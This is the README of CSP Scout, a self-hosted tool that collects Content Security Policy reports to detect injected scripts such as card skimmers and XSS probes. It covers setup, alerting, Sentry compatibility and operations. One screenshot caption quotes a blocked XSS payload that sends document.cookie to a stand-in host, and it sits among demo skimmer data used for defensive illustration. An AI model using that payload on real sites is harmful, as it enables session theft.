<p align="center">
  <img src="docs/brand/social-preview.png" alt="CSP Scout: see what your CSP blocks" width="840">
</p>

# CSP Scout

<a href="https://buymeacoffee.com/achimgrolimund"><img src="https://img.buymeacoffee.com/button-api/?text=Buy%20me%20a%20coffee&emoji=%E2%98%95&slug=achimgrolimund&button_colour=FFDD00&font_colour=000000&font_family=Cookie&outline_colour=000000&coffee_colour=ffffff" alt="Buy me a coffee" height="40"></a>

CSP Scout collects, stores and analyzes Content Security Policy reports. It is self-hosted, privacy-friendly and live: you see which scripts, hosts and inline code your policy blocks, spot injected code such as card skimmers or XSS probes as soon as it appears, and triage what needs fixing. Roadmap and status: [PLAN.md](PLAN.md).

The user interface is available in English and German. It starts in your browser's language (English otherwise); change it in the user menu at the bottom of the sidebar.

![Dashboard: KPIs, violations over time with anomaly markers, blocked hosts and newly seen hosts](docs/screenshots/dashboard.png)

## What it shows

| | |
|---|---|
| ![Issues under investigation: a card skimmer and an XSS probe](docs/screenshots/issues.png) | ![Issue detail of a card skimmer on the checkout pages](docs/screenshots/issue-skimmer.png) |
| **Issues.** Identical violations are grouped. The demo shows a card skimmer (`cdn-analytics-stats.xyz`) on the checkout pages and an XSS probe (`xss-probe.top`) under investigation. | **Issue detail.** Hourly history, affected pages, browsers, environments and releases, the latest reports, and the team's comments. |
| ![Explorer with a report showing a blocked XSS payload](docs/screenshots/explorer-xss.png) | ![The complete dashboard](docs/screenshots/dashboard-full.png) |
| **Explorer.** Every report with filters and a detail drawer. Here the browser blocked `fetch('//xss-probe.top/c?d='+document.cookie)` on `/search`. | **Full dashboard.** Directives, violation types, pages, source files, mode, browser, device, environment and a weekly pattern. |

The screenshots show 14 days of generated demo data for `shop.example.com`, `www.example.com` and `app.example.com`.

## Architecture

| Part | Technology | Folder |
|---|---|---|
| Backend | Rust (axum) | `backend/` |
| Frontend | Nuxt 4 (SPA), served by nginx | `frontend/` |
| Edge proxy | Envoy: `/api/` and `/r/` go to the backend, everything else to the frontend | `deploy/envoy/` |
| Database | PostgreSQL 18 (default) or pgrust | – |
| Cache and realtime | Valkey | – |

How a CSP report travels from the browser into the database:

![A CSP report: accepted by the ingest handler, queued, written by a batch writer in one PostgreSQL transaction, then picked up by the alert dispatcher](docs/diagrams/ingest-flow.gif)

The diagram source is [`docs/diagrams/ingest-flow.sequence.json`](docs/diagrams/ingest-flow.sequence.json) (rendered with Archify).

Why it is built this way: [Architecture Decision Records](docs/adr/README.md).

## Quickstart (everything in containers)

```sh
cp .env.example .env           # set POSTGRES_PASSWORD
docker compose up -d --build   # or: podman compose up -d --build
```

- UI: http://localhost:8080 (for the login, see below)
- Health: http://localhost:8080/api/health
- Ready (DB and Valkey): http://localhost:8080/api/ready

On startup the backend waits for the database and Valkey by itself, retrying with backoff and logging the cause. It then applies the migrations.

With [just](https://just.systems): `just up`, `just logs backend`, `just down`.
For Podman: `just compose="podman compose" up`.

## Sending CSP reports

On first start the backend creates the project `default` with an ingest key and logs its path once:

```sh
docker compose logs backend | grep report_uri     # "/r/<key>"
```

Add this path to your own website. Use both variants so that old and new browsers report:

```
Reporting-Endpoints: csp="https://cspscout.example.org/r/<key>"
Content-Security-Policy-Report-Only: default-src 'self'; script-src 'self' 'report-sample'; style-src 'self' 'report-sample'; report-uri https://cspscout.example.org/r/<key>; report-to csp
```

`'report-sample'` makes the browser include the first 40 characters of blocked inline code, `eval` and Trusted Types sinks in the report. csp-scout shows it as the script sample.

Accepted are `application/csp-report` (report-uri), `application/reports+json` (Reporting API) and `application/json`, up to 256 KB and 100 reports per request. The response is `204`, also for reports that are discarded because of `allowed_hosts`.

Privacy: query strings, credentials and fragments are removed from all stored URLs (`KEEP_QUERY_STRINGS=true` keeps query strings). IP addresses are never stored, only `HMAC(secret key, day, IP)`. The same visitor can be counted within one UTC day, but not across days.

## Sentry SDKs

CSP Scout accepts the official Sentry SDKs (epic #1, protocol notes in [docs/sentry](docs/sentry/README.md)). Copy the DSN of an ingest key from **Settings → Projects** and use it in place of the Sentry DSN:

```js
Sentry.init({ dsn: "https://<key>@cspscout.example.org/<project id>" })
```

Envelopes are authenticated, decompressed (`gzip`, `deflate`, `br`, `zstd`), rate-limited and answered as Sentry does. Error events become issues next to the CSP issues (grouping: [ADR 0016](docs/adr/0016-error-grouping-v1.md)). An error issue shows the exception chain with source lines, breadcrumbs, context, tag distribution and every event; logs, sessions and the other item types are accepted and dropped until their phase. SDK drop counts from `client_report` show up in `/metrics` (`cspscout_sentry_client_discarded_total`).

**Source maps.** Create an upload token under **Settings → Upload tokens** (analysts and admins; the token can only upload for its projects and read nothing, [ADR 0014](docs/adr/0014-project-scoped-upload-tokens.md)). Then, after a build with source maps:

```sh
export SENTRY_URL=https://cspscout.example.org SENTRY_AUTH_TOKEN=sntryu_… SENTRY_ORG=default SENTRY_PROJECT=<project slug>
npx @sentry/cli sourcemaps inject ./dist
npx @sentry/cli sourcemaps upload ./dist
```

Stack frames of later events show the original file, line, function and code. Only bundles with debug IDs count (`inject`, or the Sentry bundler plugins); release-based matching is not supported. Files are kept in the blob store ([ADR 0012](docs/adr/0012-blob-storage-via-object-store.md)): the `blob-data` volume, or an S3-compatible bucket with `S3_BUCKET` and `AWS_*` (see `.env.example`); several backend instances need S3. A map nobody used for 90 days is deleted. `scripts/sentry-demo` is a small app to try it.

CSP reports that go to Sentry today only change the host: `report-uri https://cspscout.example.org/api/<project id>/security/?sentry_key=<key>&sentry_environment=prod` stores them like `/r/<key>` reports (`sentry_environment` and `sentry_release` become `env` and `release`).

Limits: 10 MiB per envelope after decompression, `RATE_LIMIT_SENTRY` items per minute per key and data category (default 60 000; above: `429` with `Retry-After` and `X-Sentry-Rate-Limits`), and the per-visitor `RATE_LIMIT_IP` shared with `/r/`.

Each project has a privacy level for Sentry data (admins only, audited, [ADR 0015](docs/adr/0015-per-project-privacy-levels.md)): `strict` (default) or `identified`.

## Local development

```sh
just dev-deps       # DB and Valkey in containers, on 127.0.0.1
just dev-backend    # cargo run, port 8080, credentials from .env
just dev-frontend   # nuxt dev, port 3000, proxies /api to :8080
just test-db        # integration tests against the dev-deps DB (PostgreSQL or pgrust)
```

Migrations live in `backend/migrations/`. They are plain SQL, run on PostgreSQL and pgrust, and are embedded in the binary. A new migration is a new file with a higher number; never change an existing one.

## Choosing the database

In `.env`:

```sh
# pgrust (beta, AGPL-3.0, PG18-compatible), with its own volume per engine
DB_IMAGE=docker.io/malisper/pgrust:v0.4-beta
DB_VOLUME=cspscout-db-pgrust

# External PostgreSQL
PGHOST=db.example.org
PGSSLMODE=require
```

To start with an external database and without the local DB container: `docker compose up -d --scale db=0`.
The database user needs permission to create tables and the `pg_trgm` extension in its database (or an admin creates `pg_trgm` beforehand).

## Login and roles

On first start the backend creates the user `root` (admin). The password is `ROOT_PASSWORD` from `.env`; if that is empty, a random password is generated once and written to the log:

```sh
docker compose logs backend | grep -i password
```

It must be changed on first login. An admin creates further users under *Settings → Users*; each gets a one-time initial password.

| Role | May |
|---|---|
| Viewer | read the dashboard, explorer and issues, export |
| Analyst | additionally: set issue status, comment, save and share views, manage alert rules |
| Admin | additionally: users, projects, ingest keys, integrations, settings, audit log |

Security: passwords are hashed with Argon2id (64 MiB, 3 iterations) and need at least 12 characters and a zxcvbn score of 3 or more. The session cookie is `HttpOnly`, `SameSite=Strict` and `Secure` (with the `__Host-Http-` prefix) and ends with the browser session. On the server it expires after 8 hours idle and after 7 days at most. Write requests must come from the same origin. After 5 failed attempts per user (20 per IP) the login is locked with exponential backoff, for at most 15 minutes.

Set `COOKIE_SECURE=false` only when the UI is reached over plain HTTP on a host other than `localhost` (a test VM, for example). Production runs over HTTPS.

## Using CSP Scout

- **Dashboard:** KPIs compared with the previous period, and a timeline by directive with anomaly markers (hours far above the 7-day mean). Further panels show blocked hosts, newly seen hosts and scripts, the type of violation, affected pages and source files, browser, device, environment and a weekly pattern. Newly seen hosts are the most common sign of injected code. Click a value to filter by it; drag across the timeline to select a time range.
- **Filters:** field → operator → values from a pick list with counts, so you never have to type strings. Filters are part of the URL and can be shared. Noise (browser extensions and registered noise hosts) is hidden by default.
- **Explorer:** every report, with live insertion and a detail view (script sample, policy, raw JSON). Export to CSV or JSON. Saved views can be private or shared, and favorites appear in the sidebar.
- **Issues:** identical violations are grouped. You get triage status, regression detection (resolved and seen again), comments and bulk actions.
- **Live:** new reports appear within 1–3 s. New issues and regressions show up as notifications.
- **Search:** `Ctrl+K` / `⌘K` opens the command palette (pages, views, open issues).

## Alerts

CSP Scout sends a message when something matters. An admin adds **integrations** under *Settings → Integrations*; analysts add **alert rules** per project under *Settings → Alerts* (or *Create alert* in the explorer, which takes the current filter). A rule sends to one or more integrations at once.

| Trigger | Fires when |
|---|---|
| New issue | a violation is seen for the first time in the project |
| Regressed issue | a resolved issue fires again |
| New blocked host | a blocked host appears for the first time in the project |
| Threshold | more than N reports match the filter within W minutes; one message when it starts, one when it ends |
| Volume anomaly | an hour has far more reports than the same hour on the previous 7 days; checked once per hour |

Events found in the same 10 s are bundled into one message per rule and integration, and each integration sends at most `ALERT_MAX_PER_HOUR` (default 30) messages per hour. Messages contain the project, directive, blocked kind, hosts and counts, never paths, URLs, samples or query strings. With `PUBLIC_URL` set, they link back to the issue or explorer. Failed deliveries are retried after 30 s, 2, 10 and 30 minutes and 1 hour; the delivery log of each rule and integration shows what was sent.

Setup:

1. Set `SECRETS_KEY` in `.env` (`openssl rand -base64 32`) and keep it with your backups. Tokens and signing secrets are stored encrypted with it and never shown again.
2. Set `PUBLIC_URL` to the address of the UI.
3. Add an integration and click *Send test*.

**ntfy** ([ntfy.sh](https://ntfy.sh) or self-hosted): server URL, topic, optional access token or username and password. On ntfy.sh anyone who knows a topic can read it: use a hard-to-guess topic or a token. To try it locally: `docker run -p 8090:80 binwiederhier/ntfy serve`, server `http://localhost:8090`.

**Webhook:** a `POST` with JSON (`"version": 1`, `trigger`, `state`, `severity`, `title`, `body`, `url`, `project`, `rule`, `items`, `total`), signed per [Standard Webhooks](https://www.standardwebhooks.com/). The signing secret (`whsec_…`) is shown once when the integration is created. Verify a request like this:

```python
import base64, hashlib, hmac
def verify(secret, headers, body):
    key = base64.b64decode(secret.removeprefix("whsec_"))
    signed = f"{headers['webhook-id']}.{headers['webhook-timestamp']}.{body}".encode()
    expected = base64.b64encode(hmac.new(key, signed, hashlib.sha256).digest()).decode()
    return any(hmac.compare_digest(f"v1,{expected}", s) for s in headers["webhook-signature"].split())
```

`webhook-id` stays the same on retries, so receivers can drop duplicates. An optional auth header (e.g. `Authorization: Bearer …`) is sent as well. Integration targets are not restricted: an admin can point them at internal addresses (see [ADR 0010](docs/adr/0010-alerting-integrations-rules-and-outbox.md)).

## Sender metadata

Besides the CSP report, CSP Scout stores what the browser sends along: the user agent (browser with version, operating system, device type), `Accept-Language`, and for the Reporting API the upload delay (`age`). A website adds its own attributes as a query on the report URL:

```
report-uri https://cspscout.example.org/r/<key>?env=prod&release=1.4.2&team=shop
```

`env` and `release` are dedicated fields. All others (up to 10, keys `a–z0–9_.-`) become tags in the filter ("Tag team").

## The UI monitors itself

The UI is served with a strict CSP: `script-src 'self'` plus hashes of the few inline scripts, computed at build time. It reports violations to the built-in project **CSPScout UI** (key `cspscout-ui-reports`). To turn this off, revoke that key under *Settings → Projects*.

## Production

```sh
mkdir -p deploy/certs   # fullchain.pem + privkey.pem, e.g. from certbot
docker compose -f compose.yaml -f deploy/compose.prod.yaml up -d --build
```

Envoy terminates TLS (TLS 1.2+, HTTP/2), redirects port 80 to HTTPS and sets HSTS. Renewed certificates are picked up without a restart. All containers run as non-root with a read-only file system.

Monitoring: `GET /metrics` (Prometheus format) on the backend, port 8080. It is only reachable inside the container network; Envoy does not forward it. Key metrics: `cspscout_queue_depth`, `cspscout_reports_dropped_total`, `cspscout_write_errors_total`.

Throughput: reports are written by `INGEST_WRITERS` parallel writers (default 4, one database connection each). Each writer owns a share of the issues, so they never wait on each other's rows. Raise it if `cspscout_queue_depth` stays high while the database still has CPU to spare. Dashboard queries run in their own pool with a 30 s `statement_timeout` (answered with 503), so they can never stall intake. Visitor and issue counts are HyperLogLog estimates in Valkey (about 1 % error); filtered views count them on the raw reports.

### Run a release

Every release publishes images for amd64 and arm64 on GHCR, tagged `X.Y.Z`, `X.Y` and `latest`. Pin `X.Y.Z` or the digest:

```sh
export IMAGE_PREFIX=ghcr.io/saldio-systems/csp-scout IMAGE_TAG=0.1.0
docker compose -f compose.yaml -f deploy/compose.prod.yaml pull
docker compose -f compose.yaml -f deploy/compose.prod.yaml up -d --no-build
```

The [GitHub Release](https://github.com/Saldio-Systems/csp-scout/releases) also has static Linux binaries (`cspscout-vX.Y.Z-{x86_64,aarch64}-unknown-linux-musl.tar.gz`, no dependencies) and the built UI (`cspscout-frontend-vX.Y.Z.tar.gz`, with its nginx config). Each file has an SPDX SBOM next to it. To verify a download and an image:

```sh
sha256sum -c SHA256SUMS --ignore-missing
gh attestation verify cspscout-v0.1.0-x86_64-unknown-linux-musl.tar.gz -R Saldio-Systems/csp-scout
gh attestation verify oci://ghcr.io/saldio-systems/csp-scout-backend:0.1.0 -R Saldio-Systems/csp-scout
docker buildx imagetools inspect ghcr.io/saldio-systems/csp-scout-backend:0.1.0 --format '{{ json .SBOM }}'
```

The container images are the recommended way to run in production.

How releases are made, and how to cut one: [docs/releasing.md](docs/releasing.md).

### Retention

Configurable under *Settings → General*. Defaults: raw data 30 days, hourly rollups 13 months. Minute rollups are kept for 8 days. Deletion runs hourly in small steps under an advisory lock, so several backend instances are fine.

### Backup and restore

```sh
# Backup (runs while the system is live, consistent)
docker compose exec -T db pg_dump -U cspscout -Fc cspscout > cspscout-$(date +%F).dump

# Restore into an empty database
docker compose stop backend
docker compose exec -T db pg_restore -U cspscout -d cspscout --clean --if-exists < cspscout-2026-12-11.dump
docker compose start backend
```

Valkey holds only login locks, rate limits and caches, so it needs no backup. Sessions live in the database. Uploaded source maps live in the blob store (`blob-data` volume or S3): back it up with the database, or upload the maps again after a restore.

### Upgrade

Pull or build the new images and restart. Migrations run automatically on startup and only move forward. Take a backup first.

## Load and demo data

```sh
python scripts/loadgen/loadgen.py --url http://localhost:8080 --key <ingest key> --rate 20 --duration 300 --skimmer --spike 20
```

The generator sends a realistic mix: analytics and font hosts, inline code, eval, browser extensions (noise), report-only and enforce, legacy and Reporting API formats, several browsers and devices, and an occasional new origin. `--skimmer` simulates a card skimmer on checkout pages, `--spike` a burst every minute. It needs only the Python standard library.

### Load test: PostgreSQL vs. pgrust

```sh
./scripts/loadtest/run.sh                      # Linux/macOS: 5 min each, 2000 ingest req/s + 10 dashboard queries/s
./scripts/loadtest/run.sh -IngestRate 5000 -Duration 2m -Engines pgrust
```

```powershell
./scripts/loadtest/run.ps1                     # Windows, same parameters
./scripts/loadtest/run.ps1 -IngestRate 5000 -Duration 2m -Engines pgrust
```

`just loadtest <args>` picks the right script. `run.sh` also accepts `--engines postgres,pgrust --duration 2m --ingest-rate 5000 --query-rate 20 --keep`. It needs bash, curl and Podman. With rootless Podman on Linux, enable the API socket first: `systemctl --user enable --now podman.socket`.

The script starts Prometheus, Grafana and the Podman exporter. It then runs the same k6 test (`scripts/loadtest/k6.js`) for each engine in turn, each on a fresh database. Measured are:

- **RED:** Envoy, per endpoint
- **Ingest pipeline:** `/metrics` on the backend
- **Database, read vs. write:** dashboard query latency and failures, write throughput and time per batch, database CPU and disk
- **CPU, RAM, disk and network per container:** Podman exporter

Every series carries the label `engine`. Results:

- Grafana (http://127.0.0.1:3000, dashboard "CSPScout Load Test"): select a time range covering both runs; the table "Engine-Vergleich" (engine comparison) puts them side by side
- `scripts/loadtest/results/compare.md`: comparison table
- `scripts/loadtest/results/<engine>-k6.json`: the client's view

Monitoring keeps running after the test. Stop it with `podman compose -f compose.yaml -f scripts/loadtest/compose.loadtest.yaml down`.

## Brand

Logo, mark and app icon are in [`docs/brand/`](docs/brand/) as SVG, with light and dark variants. The social preview image is `docs/brand/social-preview.png` (English) and `docs/brand/social-preview-de.png` (German). The favicon set (`.ico`, SVG, Apple touch icon, web manifest icons) is in `frontend/public/`.

## License

Apache-2.0, see [LICENSE](LICENSE) and [NOTICE](NOTICE).
